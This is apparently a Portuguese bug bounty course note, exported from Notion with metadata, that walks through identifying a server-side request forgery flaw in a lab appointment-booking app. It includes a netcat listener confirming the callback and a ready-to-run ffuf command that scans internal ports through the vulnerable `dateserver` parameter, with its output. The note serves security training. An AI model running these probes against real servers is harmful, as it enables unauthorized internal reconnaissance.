---
tipo: curso
notion_id: 1c3b843c69aa81a1ad9dfa9a46079c39
fonte_url: https://app.notion.com/p/1c3b843c69aa81a1ad9dfa9a46079c39
titulo_original: Identifying SSRF
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Server-side Attacks
- Server-side Attack Notes
tags_originais:
- SSRF
ultima_edicao_origem: '2025-03-27T17:43:37.471Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Server-side Attacks/Server-side Attack Notes/Identifying SSRF 1c3b843c69aa81a1ad9dfa9a46079c39.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: Server-side Attacks
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Identifying SSRF

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Server-side Attacks|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: SSRF
Página: 3

### Confirmando SSRF

Após discutir o básico das vulnerabilidades SSRF, vamos direto para um exemplo de aplicação web.

### Confirmando SSRF

Ao observar a aplicação web, somos recebidos com algum texto genérico e uma funcionalidade para agendar compromissos:

![[99 - Anexos/GDS Defence/attachments/a97ab798-13db-47e8-b0b8-101ee49c151d/Untitled.png]]

Após verificar a disponibilidade de uma data, podemos observar a seguinte requisição no Burp:

![[99 - Anexos/GDS Defence/attachments/aac72a7d-8f68-4f42-adde-c9916f3b5938/Untitled.png]]

Como podemos ver, a requisição contém a data escolhida e uma URL no parâmetro `dateserver`. Isso indica que o servidor web busca as informações de disponibilidade de um sistema separado determinado pela URL passada neste parâmetro POST.

Para confirmar uma vulnerabilidade SSRF, vamos fornecer uma URL apontando para o nosso sistema na aplicação web:

![[99 - Anexos/GDS Defence/attachments/1086c8e3-a903-458b-b590-2f4a58d79c12/Untitled.png]]

Em um ouvinte netcat, podemos receber uma conexão, confirmando assim o SSRF:

```bash
Gabriel D@htb[/htb]$ nc -lnvp 8000

listening on [any] 8000 ...
connect to [172.17.0.1] from (UNKNOWN) [172.17.0.2] 38782
GET /ssrf HTTP/1.1
Host: 172.17.0.1:8000
Accept: */*
```

Para determinar se a resposta HTTP reflete a resposta SSRF para nós, vamos apontar a aplicação web para ela mesma, fornecendo a URL `http://127.0.0.1/index.php`:

![[99 - Anexos/GDS Defence/attachments/3b53c3f1-efd6-41a7-90fe-891ea370ef0d/Untitled.png]]

Como a resposta contém o código HTML da aplicação web, a vulnerabilidade SSRF não é cega, ou seja, a resposta é exibida para nós.

### Enumerando o Sistema

Podemos usar a vulnerabilidade SSRF para conduzir uma varredura de portas no sistema e enumerar os serviços em execução. Para isso, precisamos ser capazes de inferir se uma porta está aberta ou não a partir da resposta ao nosso payload SSRF. Se fornecermos uma porta que assumimos estar fechada (como 81), a resposta conterá uma mensagem de erro:

![[99 - Anexos/GDS Defence/attachments/a1cd789d-104e-4227-b751-aafcad6a0c9d/Untitled.png]]

Isso nos permite realizar uma varredura de portas internas do servidor web através da vulnerabilidade SSRF. Podemos fazer isso usando um fuzzer como `ffuf`. Primeiro, vamos criar uma wordlist das portas que queremos escanear. Neste caso, usaremos as primeiras 10.000 portas:

```bash
Gabriel D@htb[/htb]$ seq 1 10000 > ports.txt
```

Depois, podemos fuzz todas as portas abertas filtrando as respostas que contêm a mensagem de erro que identificamos anteriormente.

```bash
Gabriel D@htb[/htb]$ ffuf -w ./ports.txt -u http://172.17.0.2/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01" -fr "Failed to connect to"

<SNIP>

[Status: 200, Size: 45, Words: 7, Lines: 1, Duration: 0ms]
    * FUZZ: 3306
[Status: 200, Size: 8285, Words: 2151, Lines: 158, Duration: 338ms]
    * FUZZ: 80
```

Os resultados mostram que o servidor web executa um serviço na porta 3306, tipicamente usada para um banco de dados SQL. Se o servidor web executar outros serviços internos, como aplicações web internas, também poderíamos identificá-los e acessá-los através da vulnerabilidade SSRF.

4o
